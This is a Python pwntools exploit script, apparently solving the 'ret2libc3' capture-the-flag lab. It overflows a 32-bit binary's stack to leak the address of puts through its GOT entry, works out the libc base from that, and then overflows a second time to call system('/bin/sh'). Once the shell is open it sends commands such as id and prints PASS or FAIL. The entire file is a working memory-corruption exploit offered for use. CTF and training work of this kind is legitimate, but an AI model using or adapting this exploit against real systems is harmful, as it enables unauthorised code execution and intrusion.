#!/usr/bin/env python3
# -*- coding: utf-8 -*-
from __future__ import annotations

import sys

from pwn import ELF, context, log, p32, process, u32

context(arch="i386", os="linux", log_level="info")

BIN = "/root/lab2/targets/ex2a/ret2libc3"
LIBC = "/lib/i386-linux-gnu/libc.so.6"
OFFSET1 = 112
OFFSET2_CANDIDATES = (104, 112)

elf = ELF(BIN, checksec=False)
libc = ELF(LIBC, checksec=False)

puts_plt = elf.plt["puts"]
puts_got = elf.got["puts"]
main = elf.symbols["main"]
puts_off = libc.symbols["puts"]
system_off = libc.symbols["system"]
binsh_off = next(libc.search(b"/bin/sh\x00"))

log.info(f"puts@plt   = {puts_plt:#x}")
log.info(f"puts@got   = {puts_got:#x}")
log.info(f"main       = {main:#x}")
log.info(f"运行时 libc = {LIBC}  buildid={libc.buildid.hex() if libc.buildid else 'n/a'}")
log.info(f"  puts   +{puts_off:#x}   system +{system_off:#x}   /bin/sh +{binsh_off:#x}")


def attempt(off2: int) -> bool:
    p = process(BIN)
    p.recvuntil(b"Can you find it !?")

    p.sendline(b"A" * OFFSET1 + p32(puts_plt) + p32(main) + p32(puts_got))
    raw = p.recvn(4)
    leak = u32(raw)
    base = leak - puts_off
    log.info(f"泄漏 puts={leak:#x}  ->  libc base={base:#x}")
    if base & 0xFFF:
        log.warning("base 未页对齐，放弃")
        p.close()
        return False

    p.recvuntil(b"Can you find it !?")
    payload = b"B" * off2 + p32(base + system_off) + p32(0) + p32(base + binsh_off)
    p.sendline(payload)
    p.sendline(b"echo R2L3_PWNED_$((6*7))")
    p.sendline(b"id")
    p.sendline(b"exit")
    out = p.recvall(timeout=5)
    p.close()
    ok = b"R2L3_PWNED_42" in out
    if ok:
        print(out.decode("utf-8", "replace"))
    return ok


for off2 in OFFSET2_CANDIDATES:
    log.info(f"尝试阶段2 offset={off2}")
    if attempt(off2):
        print("\n==== 结论 ====")
        print("两次劫持成功，system('/bin/sh') 生效 : True")
        print(f"阶段2 实际偏移 = {off2}")
        print("RESULT: PASS")
        sys.exit(0)

print("\n==== 结论 ====")
print("所有候选偏移均失败")
print("RESULT: FAIL")
sys.exit(1)
